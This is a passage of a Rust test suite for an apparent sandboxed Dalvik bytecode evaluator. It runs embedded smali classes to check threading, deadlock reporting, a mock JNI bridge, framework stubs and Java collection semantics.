    invoke-virtual {v0, v1}, Ljava/lang/ThreadLocal;->set(Ljava/lang/Object;)V

    new-instance v1, Ljava/util/concurrent/CountDownLatch;
    const/4 v2, 0x2
    invoke-direct {v1, v2}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V
    new-instance v2, Ljava/util/concurrent/locks/ReentrantLock;
    invoke-direct {v2}, Ljava/util/concurrent/locks/ReentrantLock;-><init>()V

    new-instance v3, Ltest/LatchWorker;
    const-string v4, &quot;w1&quot;
    invoke-direct {v3, v1, v2, v4}, Ltest/LatchWorker;-><init>(Ljava/util/concurrent/CountDownLatch;Ljava/util/concurrent/locks/ReentrantLock;Ljava/lang/String;)V
    new-instance v4, Ljava/lang/Thread;
    invoke-direct {v4, v3}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    new-instance v5, Ltest/LatchWorker;
    const-string v6, &quot;w2&quot;
    invoke-direct {v5, v1, v2, v6}, Ltest/LatchWorker;-><init>(Ljava/util/concurrent/CountDownLatch;Ljava/util/concurrent/locks/ReentrantLock;Ljava/lang/String;)V
    new-instance v6, Ljava/lang/Thread;
    invoke-direct {v6, v5}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    invoke-virtual {v4}, Ljava/lang/Thread;->start()V
    invoke-virtual {v6}, Ljava/lang/Thread;->start()V
    invoke-virtual {v1}, Ljava/util/concurrent/CountDownLatch;->await()V

    invoke-virtual {v0}, Ljava/lang/ThreadLocal;->get()Ljava/lang/Object;
    move-result-object v3
    const-string v4, &quot;main-tl&quot;
    invoke-virtual {v4, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v3
    sget v4, Ltest/CoopDriver;->lockCounter:I
    sget v5, Ltest/CoopDriver;->tlOk:I
    add-int/2addr v4, v5
    add-int/2addr v4, v3
    return v4
.end method

.method public static testHandlerThreadDelayedAndInterrupt()I
    .registers 8
    const/4 v0, 0x0
    sput v0, Ltest/CoopDriver;->looperSeen:I
    sput v0, Ltest/CoopDriver;->interruptedOk:I

    new-instance v0, Landroid/os/HandlerThread;
    const-string v1, &quot;ht-coop&quot;
    invoke-direct {v0, v1}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Landroid/os/HandlerThread;->start()V
    invoke-virtual {v0}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;
    move-result-object v1
    new-instance v2, Landroid/os/Handler;
    invoke-direct {v2, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V
    new-instance v3, Ljava/util/concurrent/CountDownLatch;
    const/4 v4, 0x1
    invoke-direct {v3, v4}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V
    new-instance v4, Ltest/LooperTask;
    invoke-direct {v4, v3}, Ltest/LooperTask;-><init>(Ljava/util/concurrent/CountDownLatch;)V
    const-wide/16 v5, 0x32
    invoke-virtual {v2, v4, v5, v6}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z
    invoke-virtual {v3}, Ljava/util/concurrent/CountDownLatch;->await()V
    invoke-virtual {v0}, Landroid/os/HandlerThread;->quit()Z
    invoke-virtual {v0}, Landroid/os/HandlerThread;->join()V

    # Interrupt a sleeping worker thread.
    new-instance v4, Ltest/SleeperWorker;
    invoke-direct {v4}, Ltest/SleeperWorker;-><init>()V
    new-instance v5, Ljava/lang/Thread;
    invoke-direct {v5, v4}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v5}, Ljava/lang/Thread;->start()V
    invoke-virtual {v5}, Ljava/lang/Thread;->interrupt()V
    invoke-virtual {v5}, Ljava/lang/Thread;->join()V

    sget v6, Ltest/CoopDriver;->looperSeen:I
    sget v7, Ltest/CoopDriver;->interruptedOk:I
    add-int/2addr v6, v7
    return v6
.end method
"
    .replace("&quot;", "\"");

    let queue_consumer = r".class public Ltest/QueueConsumer;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private final q:Ljava/util/concurrent/LinkedBlockingQueue;

.method public constructor <init>(Ljava/util/concurrent/LinkedBlockingQueue;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/QueueConsumer;->q:Ljava/util/concurrent/LinkedBlockingQueue;
    return-void
.end method

.method public run()V
    .registers 3
    iget-object v0, p0, Ltest/QueueConsumer;->q:Ljava/util/concurrent/LinkedBlockingQueue;
    invoke-virtual {v0}, Ljava/util/concurrent/LinkedBlockingQueue;->take()Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Ljava/lang/String;
    sput-object v1, Ltest/CoopDriver;->queueOut:Ljava/lang/String;
    return-void
.end method
";

    let monitor_waiter = r".class public Ltest/MonitorWaiter;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private final lock:Ljava/lang/Object;

.method public constructor <init>(Ljava/lang/Object;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/MonitorWaiter;->lock:Ljava/lang/Object;
    return-void
.end method

.method public run()V
    .registers 3
    iget-object v0, p0, Ltest/MonitorWaiter;->lock:Ljava/lang/Object;
    monitor-enter v0
    :loop
    sget v1, Ltest/CoopDriver;->monitorReady:I
    if-nez v1, :done
    invoke-virtual {v0}, Ljava/lang/Object;->wait()V
    goto :loop
    :done
    const/4 v1, 0x1
    sput v1, Ltest/CoopDriver;->monitorSeen:I
    monitor-exit v0
    return-void
.end method
";

    let latch_worker = r".class public Ltest/LatchWorker;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private final latch:Ljava/util/concurrent/CountDownLatch;
.field private final lock:Ljava/util/concurrent/locks/ReentrantLock;
.field private final tag:Ljava/lang/String;

.method public constructor <init>(Ljava/util/concurrent/CountDownLatch;Ljava/util/concurrent/locks/ReentrantLock;Ljava/lang/String;)V
    .registers 4
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/LatchWorker;->latch:Ljava/util/concurrent/CountDownLatch;
    iput-object p2, p0, Ltest/LatchWorker;->lock:Ljava/util/concurrent/locks/ReentrantLock;
    iput-object p3, p0, Ltest/LatchWorker;->tag:Ljava/lang/String;
    return-void
.end method

.method public run()V
    .registers 5
    sget-object v0, Ltest/CoopDriver;->tl:Ljava/lang/ThreadLocal;
    iget-object v1, p0, Ltest/LatchWorker;->tag:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/ThreadLocal;->set(Ljava/lang/Object;)V
    invoke-static {}, Ljava/lang/Thread;->yield()V

    iget-object v2, p0, Ltest/LatchWorker;->lock:Ljava/util/concurrent/locks/ReentrantLock;
    invoke-virtual {v2}, Ljava/util/concurrent/locks/ReentrantLock;->lock()V
    sget v3, Ltest/CoopDriver;->lockCounter:I
    add-int/lit8 v3, v3, 0x1
    sput v3, Ltest/CoopDriver;->lockCounter:I
    invoke-virtual {v2}, Ljava/util/concurrent/locks/ReentrantLock;->unlock()V

    invoke-virtual {v0}, Ljava/lang/ThreadLocal;->get()Ljava/lang/Object;
    move-result-object v3
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v3
    if-eqz v3, :skip
    sget v3, Ltest/CoopDriver;->tlOk:I
    add-int/lit8 v3, v3, 0x1
    sput v3, Ltest/CoopDriver;->tlOk:I
    :skip
    iget-object v0, p0, Ltest/LatchWorker;->latch:Ljava/util/concurrent/CountDownLatch;
    invoke-virtual {v0}, Ljava/util/concurrent/CountDownLatch;->countDown()V
    return-void
.end method
";

    let looper_task = r".class public Ltest/LooperTask;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private final latch:Ljava/util/concurrent/CountDownLatch;

.method public constructor <init>(Ljava/util/concurrent/CountDownLatch;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/LooperTask;->latch:Ljava/util/concurrent/CountDownLatch;
    return-void
.end method

.method public run()V
    .registers 2
    const/4 v0, 0x1
    sput v0, Ltest/CoopDriver;->looperSeen:I
    iget-object v0, p0, Ltest/LooperTask;->latch:Ljava/util/concurrent/CountDownLatch;
    invoke-virtual {v0}, Ljava/util/concurrent/CountDownLatch;->countDown()V
    return-void
.end method
";

    let sleeper_worker = r".class public Ltest/SleeperWorker;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public run()V
    .registers 3
    const-wide/32 v0, 0xea60
    :try_s
    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_e
    return-void
    .catch Ljava/lang/InterruptedException; {:try_s .. :try_e} :caught
    :caught
    move-exception v0
    const/4 v1, 0x1
    sput v1, Ltest/CoopDriver;->interruptedOk:I
    return-void
.end method
";

    with_smali(
        &[
            ("CoopDriver.smali", &driver),
            ("QueueConsumer.smali", queue_consumer),
            ("MonitorWaiter.smali", monitor_waiter),
            ("LatchWorker.smali", latch_worker),
            ("LooperTask.smali", looper_task),
            ("SleeperWorker.smali", sleeper_worker),
        ],
        |p| {
            let lift = lift_fn(p);

            let m_queue = find_method(p, "Ltest/CoopDriver;", "testQueue", "()Ljava/lang/String;");
            let r_queue = eval_sandbox(p, &lift, None, None, &base_req(m_queue, Vec::new()));
            assert_eq!(r_queue.status, EvalStatus::Returned, "{r_queue:?}");
            assert_eq!(wire_text(r_queue.value.as_ref().unwrap()), "hello-queue");

            let m_mon = find_method(p, "Ltest/CoopDriver;", "testMonitorWaitNotify", "()I");
            let r_mon = eval_sandbox(p, &lift, None, None, &base_req(m_mon, Vec::new()));
            assert_eq!(r_mon.status, EvalStatus::Returned, "{r_mon:?}");
            assert_eq!(r_mon.value, Some(WireValue::Int(2)));

            let m_latch = find_method(p, "Ltest/CoopDriver;", "testLatchLockAndThreadLocal", "()I");
            let r_latch = eval_sandbox(p, &lift, None, None, &base_req(m_latch, Vec::new()));
            assert_eq!(r_latch.status, EvalStatus::Returned, "{r_latch:?}");
            // 2 lock increments + 2 worker ThreadLocals + 1 main ThreadLocal = 5
            assert_eq!(r_latch.value, Some(WireValue::Int(5)));

            let m_ht = find_method(
                p,
                "Ltest/CoopDriver;",
                "testHandlerThreadDelayedAndInterrupt",
                "()I",
            );
            let r_ht = eval_sandbox(p, &lift, None, None, &base_req(m_ht, Vec::new()));
            assert_eq!(r_ht.status, EvalStatus::Returned, "{r_ht:?}");
            assert_eq!(r_ht.value, Some(WireValue::Int(2)));
        },
    )
    .expect("smali test ran");
}

/// Cooperative M:1 quantum preemption on a CPU spinlock, deterministic AB-BA deadlock dump,
/// and cross-VM `JniBridgeHost::step_native_quantum` handoff waking a parked Java `CountDownLatch`.
#[test]
fn coop_scheduler_preemption_deadlock_and_native_quantum_handoff() {
    struct AsyncNativeBridge {
        saved_latch: std::cell::RefCell<Option<WireValue>>,
        steps: std::cell::Cell<u32>,
    }

    impl JniBridgeHost for AsyncNativeBridge {
        fn load_library(&self, _: &str, _: bool, _: &mut dyn JniVmView) -> Result<(), Refusal> {
            Ok(())
        }
        fn call_native(
            &self,
            call: &NativeCall,
            _: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            assert_eq!(call.name, "startAsyncWorker");
            *self.saved_latch.borrow_mut() = call.args.first().cloned();
            Ok(None)
        }
        fn step_native_quantum(
            &self,
            _quantum: usize,
            vm: &mut dyn JniVmView,
        ) -> Result<dexrs_vm::NativeStepOutcome, Refusal> {
            let step = self.steps.get() + 1;
            self.steps.set(step);
            if step == 1 {
                return Ok(dexrs_vm::NativeStepOutcome::Yielded {
                    runnable_count: 1,
                    live_workers: 1,
                    earliest_deadline_ms: None,
                });
            }
            if let Some(latch) = self.saved_latch.borrow_mut().take() {
                vm.set_native_caller_tid(Some(10_042));
                vm.set_field(
                    "Ltest/CoopEdge;",
                    "nativeWoken",
                    "I",
                    true,
                    None,
                    &WireValue::Int(99),
                )?;
                let _ = vm.call_method(
                    "Ljava/util/concurrent/CountDownLatch;",
                    "countDown",
                    "()V",
                    false,
                    &[latch],
                )?;
                vm.set_native_caller_tid(None);
            }
            Ok(dexrs_vm::NativeStepOutcome::Idle {
                live_workers: 0,
                blocked_count: 0,
                earliest_deadline_ms: None,
                deadlock_report: None,
            })
        }
    }

    let driver = r".class public Ltest/CoopEdge;
.super Ljava/lang/Object;

.field public static volatileFlag:I
.field public static spinDone:I
.field public static nativeWoken:I

.method public static native startAsyncWorker(Ljava/util/concurrent/CountDownLatch;)V
.end method

.method public static testSpinPreemption()I
    .registers 3
    const/4 v0, 0x0
    sput v0, Ltest/CoopEdge;->volatileFlag:I
    sput v0, Ltest/CoopEdge;->spinDone:I
    new-instance v0, Ltest/SpinWorker;
    invoke-direct {v0}, Ltest/SpinWorker;-><init>()V
    new-instance v1, Ljava/lang/Thread;
    invoke-direct {v1, v0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v1}, Ljava/lang/Thread;->start()V
    const/4 v2, 0x1
    sput v2, Ltest/CoopEdge;->volatileFlag:I
    invoke-virtual {v1}, Ljava/lang/Thread;->join()V
    sget v2, Ltest/CoopEdge;->spinDone:I
    return v2
.end method

.method public static testAbBaDeadlock()I
    .registers 5
    new-instance v0, Ljava/lang/Object;
    invoke-direct {v0}, Ljava/lang/Object;-><init>()V
    new-instance v1, Ljava/lang/Object;
    invoke-direct {v1}, Ljava/lang/Object;-><init>()V
    new-instance v2, Ltest/DeadlockWorker;
    invoke-direct {v2, v1, v0}, Ltest/DeadlockWorker;-><init>(Ljava/lang/Object;Ljava/lang/Object;)V
    new-instance v3, Ljava/lang/Thread;
    invoke-direct {v3, v2}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    monitor-enter v0
    invoke-virtual {v3}, Ljava/lang/Thread;->start()V
    invoke-static {}, Ljava/lang/Thread;->yield()V
    monitor-enter v1
    monitor-exit v1
    monitor-exit v0
    const/4 v4, 0x1
    return v4
.end method

.method public static testNativeWorkerWakesLatch()I
    .registers 3
    const/4 v0, 0x0
    sput v0, Ltest/CoopEdge;->nativeWoken:I
    new-instance v0, Ljava/util/concurrent/CountDownLatch;
    const/4 v1, 0x1
    invoke-direct {v0, v1}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V
    invoke-static {v0}, Ltest/CoopEdge;->startAsyncWorker(Ljava/util/concurrent/CountDownLatch;)V
    invoke-virtual {v0}, Ljava/util/concurrent/CountDownLatch;->await()V
    sget v2, Ltest/CoopEdge;->nativeWoken:I
    return v2
.end method
";

    let spin_worker = r".class public Ltest/SpinWorker;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public run()V
    .registers 2
    :spin
    sget v0, Ltest/CoopEdge;->volatileFlag:I
    if-nez v0, :done
    goto :spin
    :done
    const/16 v0, 0x2a
    sput v0, Ltest/CoopEdge;->spinDone:I
    return-void
.end method
";

    let deadlock_worker = r".class public Ltest/DeadlockWorker;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field private final first:Ljava/lang/Object;
.field private final second:Ljava/lang/Object;

.method public constructor <init>(Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/DeadlockWorker;->first:Ljava/lang/Object;
    iput-object p2, p0, Ltest/DeadlockWorker;->second:Ljava/lang/Object;
    return-void
.end method

.method public run()V
    .registers 3
    iget-object v0, p0, Ltest/DeadlockWorker;->first:Ljava/lang/Object;
    iget-object v1, p0, Ltest/DeadlockWorker;->second:Ljava/lang/Object;
    monitor-enter v0
    invoke-static {}, Ljava/lang/Thread;->yield()V
    monitor-enter v1
    monitor-exit v1
    monitor-exit v0
    return-void
.end method
";

    with_smali(
        &[
            ("CoopEdge.smali", driver),
            ("SpinWorker.smali", spin_worker),
            ("DeadlockWorker.smali", deadlock_worker),
        ],
        |p| {
            let lift = lift_fn(p);

            // 1. Quantum preemption breaks a CPU spinlock cleanly.
            let m_spin = find_method(p, "Ltest/CoopEdge;", "testSpinPreemption", "()I");
            let r_spin = eval_sandbox(p, &lift, None, None, &base_req(m_spin, Vec::new()));
            assert_eq!(r_spin.status, EvalStatus::Returned, "{r_spin:?}");
            assert_eq!(r_spin.value, Some(WireValue::Int(42)));

            // 2. AB-BA monitor deadlock produces a deterministic diagnostic refusal.
            let m_dead = find_method(p, "Ltest/CoopEdge;", "testAbBaDeadlock", "()I");
            let r_dead = eval_sandbox(p, &lift, None, None, &base_req(m_dead, Vec::new()));
            assert_eq!(r_dead.status, EvalStatus::Refused, "{r_dead:?}");
            let msg = r_dead.refusal.as_deref().unwrap_or("");
            assert!(
                msg.contains("deadlock") && msg.contains("java-tid=1") && msg.contains("Monitor("),
                "expected deadlock dump with both threads, got: {msg}"
            );

            // 3. Cross-VM step_native_quantum wakes a parked Java CountDownLatch.await().
            let bridge = AsyncNativeBridge {
                saved_latch: std::cell::RefCell::new(None),
                steps: std::cell::Cell::new(0),
            };
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
                .with_jni_bridge(&bridge);
            let m_nat = find_method(p, "Ltest/CoopEdge;", "testNativeWorkerWakesLatch", "()I");
            let r_nat = sess.call(&base_req(m_nat, Vec::new()));
            assert_eq!(r_nat.response.status, EvalStatus::Returned, "{r_nat:?}");
            assert_eq!(r_nat.response.value, Some(WireValue::Int(99)));
            assert!(
                bridge.steps.get() >= 2,
                "expected at least 2 native quantum steps, got {}",
                bridge.steps.get()
            );
        },
    )
    .expect("smali test ran");
}

const INHERITED_STATIC_SMALI: &str = r#".class public Ltest/InheritedStaticApp;
.super Landroid/app/Application;

.method public static run()Ljava/lang/String;
    .registers 1
    invoke-static {}, Ltest/InheritedStaticApp;->getProcessName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static named()Ljava/lang/String;
    .registers 1
    const-string v0, "hello"
    invoke-virtual {v0}, Ljava/lang/String;->getBytes()[B
    move-result-object v0
    invoke-static {v0}, Ljava/util/UUID;->nameUUIDFromBytes([B)Ljava/util/UUID;
    move-result-object v0
    invoke-virtual {v0}, Ljava/util/UUID;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static admins()Ljava/util/List;
    .registers 2
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    sget-object v1, Landroid/content/Context;->DEVICE_POLICY_SERVICE:Ljava/lang/String;
    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v0
    check-cast v0, Landroid/app/admin/DevicePolicyManager;
    invoke-virtual {v0}, Landroid/app/admin/DevicePolicyManager;->getActiveAdmins()Ljava/util/List;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn inherited_statics_device_policy_and_named_uuids_answer() {
    with_smali(
        &[("InheritedStaticApp.smali", INHERITED_STATIC_SMALI)],
        |p| {
            let lift = lift_fn(p);
            let run = find_method(
                p,
                "Ltest/InheritedStaticApp;",
                "run",
                "()Ljava/lang/String;",
            );
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
            sess.set_package_name("org.example.inherited");

            let admins = find_method(
                p,
                "Ltest/InheritedStaticApp;",
                "admins",
                "()Ljava/util/List;",
            );
            let rep = sess.call(&base_req(admins, vec![]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert!(matches!(rep.response.value, Some(WireValue::Null(_))));

            let named = find_method(
                p,
                "Ltest/InheritedStaticApp;",
                "named",
                "()Ljava/lang/String;",
            );
            let rep = sess.call(&base_req(named, vec![]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "5d41402a-bc4b-3a76-b971-9d911017c592"
            );
            let rep = sess.call(&base_req(run, vec![]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "org.example.inherited"
            );
        },
    )
    .expect("smali test ran");
}

const STARTUP_CLASSES_SMALI: &str = r#".class public Ltest/Startup;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 5
    const-string v0, "(\\w+)=(\\d+)"
    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;
    move-result-object v0
    const-string v1, "a=1, bc=23"
    invoke-virtual {v0, v1}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;
    move-result-object v0
    const-string v1, "$2:$1"
    invoke-virtual {v0, v1}, Ljava/util/regex/Matcher;->replaceAll(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0

    new-instance v1, Ljava/util/concurrent/atomic/AtomicReferenceArray;
    const/4 v2, 0x2
    invoke-direct {v1, v2}, Ljava/util/concurrent/atomic/AtomicReferenceArray;-><init>(I)V
    const/4 v2, 0x1
    invoke-virtual {v1, v2, v0}, Ljava/util/concurrent/atomic/AtomicReferenceArray;->set(ILjava/lang/Object;)V
    invoke-virtual {v1, v2}, Ljava/util/concurrent/atomic/AtomicReferenceArray;->get(I)Ljava/lang/Object;
    move-result-object v0

    new-instance v1, Ljava/util/concurrent/CopyOnWriteArrayList;
    invoke-direct {v1}, Ljava/util/concurrent/CopyOnWriteArrayList;-><init>()V
    invoke-virtual {v1, v0}, Ljava/util/concurrent/CopyOnWriteArrayList;->add(Ljava/lang/Object;)Z
    invoke-virtual {v1, v0}, Ljava/util/concurrent/CopyOnWriteArrayList;->addIfAbsent(Ljava/lang/Object;)Z
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-static {v0}, Landroid/preference/PreferenceManager;->getDefaultSharedPreferences(Landroid/content/Context;)Landroid/content/SharedPreferences;
    move-result-object v0
    invoke-interface {v0}, Landroid/content/SharedPreferences;->getAll()Ljava/util/Map;
    move-result-object v0
    invoke-interface {v0}, Ljava/util/Map;->values()Ljava/util/Collection;
    move-result-object v0
    invoke-virtual {v1, v0}, Ljava/util/concurrent/CopyOnWriteArrayList;->addAll(Ljava/util/Collection;)Z
    invoke-virtual {v1}, Ljava/lang/Object;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn classes_apps_need_at_startup_work_without_the_jvm() {
    with_smali(&[("Startup.smali", STARTUP_CLASSES_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Startup;", "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "[1:a, 23:bc]"
        );
    })
    .expect("smali test ran");
}

const KEY_SMALI: &str = r#".class public Ltest/Key;
.super Ljava/lang/Object;
.field private final id:I

.method public constructor <init>(I)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput p1, p0, Ltest/Key;->id:I
    return-void
.end method

.method public hashCode()I
    .registers 2
    const/4 v0, 0x7
    return v0
.end method

.method public equals(Ljava/lang/Object;)Z
    .registers 4
    check-cast p1, Ltest/Key;
    iget v0, p0, Ltest/Key;->id:I
    iget v1, p1, Ltest/Key;->id:I
    if-ne v0, v1, :no
    const/4 v0, 0x1
    return v0
    :no
    const/4 v0, 0x0
    return v0
.end method

.method public toString()Ljava/lang/String;
    .registers 2
    const-string v0, "key"
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/util/HashSet;
    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V
    new-instance v1, Ltest/Key;
    const/4 v2, 0x1
    invoke-direct {v1, v2}, Ltest/Key;-><init>(I)V
    invoke-interface {v0, v1}, Ljava/util/Set;->add(Ljava/lang/Object;)Z
    new-instance v3, Ljava/lang/StringBuilder;
    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ltest/Key;
    invoke-direct {v1, v2}, Ltest/Key;-><init>(I)V
    invoke-interface {v0, v1}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z
    move-result v2
    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    new-instance v1, Ltest/Key;
    const/4 v2, 0x2
    invoke-direct {v1, v2}, Ltest/Key;-><init>(I)V
    invoke-interface {v0, v1}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z
    move-result v2
    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// The framework goes on with what an app's `hashCode`, `equals` or `toString` returned.
#[test]
fn collections_use_the_overrides_of_app_objects() {
    with_smali(&[("Key.smali", KEY_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Key;", "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "truefalse[key]"
        );
    })
    .expect("smali test ran");
}

/// The most specific default method runs, and a superclass method wins over it.
#[test]
fn default_methods_of_app_interfaces_run() {
    let method = |name: &str, text: &str| {
        format!(
            ".method public {name}()Ljava/lang/String;\n.registers 2\nconst-string v0, \"{text}\"\nreturn-object v0\n.end method\n"
        )
    };
    let interface = |name: &str, extends: &str, body: String| {
        format!(
            ".class public interface abstract Ltest/{name};\n.super Ljava/lang/Object;\n{extends}\n{body}"
        )
    };
    let class = |name: &str, parent: &str, implements: &str, body: String| {
        format!(
            ".class public Ltest/{name};\n.super {parent}\n{implements}\n.method public constructor <init>()V\n.registers 1\ninvoke-direct {{p0}}, {parent}-><init>()V\nreturn-void\n.end method\n{body}"
        )
    };
    let top = interface("Top", "", method("a", "top a") + &method("b", "top b"));
    let sub = interface("Sub", ".implements Ltest/Top;", method("a", "sub a"));
    let base = class("Base", "Ljava/lang/Object;", "", method("b", "base b"));
    let call = |name: &str| {
        format!(
            ".method public static {name}()Ljava/lang/String;\n.registers 1\nnew-instance v0, Ltest/Leaf;\ninvoke-direct {{v0}}, Ltest/Leaf;-><init>()V\ninvoke-interface {{v0}}, Ltest/Top;->{0}()Ljava/lang/String;\nmove-result-object v0\nreturn-object v0\n.end method\n",
            &name[4..]
        )
    };
    let leaf = class(
        "Leaf",
        "Ltest/Base;",
        ".implements Ltest/Top;\n.implements Ltest/Sub;",
        call("run_a") + &call("run_b"),
    );
    let files = [
        ("Top.smali", &*top),
        ("Sub.smali", &*sub),
        ("Base.smali", &*base),
        ("Leaf.smali", &*leaf),
    ];
    with_smali(&files, |p| {
        let lift = lift_fn(p);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        for (name, expected) in [("run_a", "sub a"), ("run_b", "base b")] {
            let run = find_method(p, "Ltest/Leaf;", name, "()Ljava/lang/String;");
            let rep = sess.call(&base_req(run, vec![]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), expected);
        }
    })
    .expect("smali test ran");
}

const ASSIGNABLE_SMALI: &str = r".class public Ltest/Assignable;
.super Ljava/util/ArrayList;

.method public static run(Ljava/lang/String;Ljava/lang/String;)Z
    .registers 3
    invoke-static {p0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    invoke-static {p1}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object p1
    invoke-virtual {v0, p1}, Ljava/lang/Class;->isAssignableFrom(Ljava/lang/Class;)Z
    move-result v0
    return v0
.end method
";

#[test]
fn is_assignable_from_follows_the_hierarchy() {
    with_smali(&[("Assignable.smali", ASSIGNABLE_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(
            p,
            "Ltest/Assignable;",
            "run",
            "(Ljava/lang/String;Ljava/lang/String;)Z",
        );
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        for (sup, sub, expected) in [
            ("test.Assignable", "test.Assignable", true),
            ("java.util.List", "test.Assignable", true),
            ("test.Assignable", "java.util.ArrayList", false),
            ("java.util.Collection", "java.util.ArrayList", true),
            ("java.util.ArrayList", "java.util.List", false),
            ("java.lang.Object", "java.util.List", true),
        ] {
            let args = vec![WireValue::string(sup), WireValue::string(sub)];
            let rep = sess.call(&base_req(run, args));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                rep.response.value,
                Some(WireValue::Boolean(expected)),
                "{sup} from {sub}"
            );
        }
    })
    .expect("smali test ran");
}

const COMPONENT_INFO_SMALI: &str = r#".class public Ltest/Discovery;
.super Ljava/lang/Object;

.method public static run(Ljava/lang/String;I)Ljava/lang/String;
    .registers 8
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
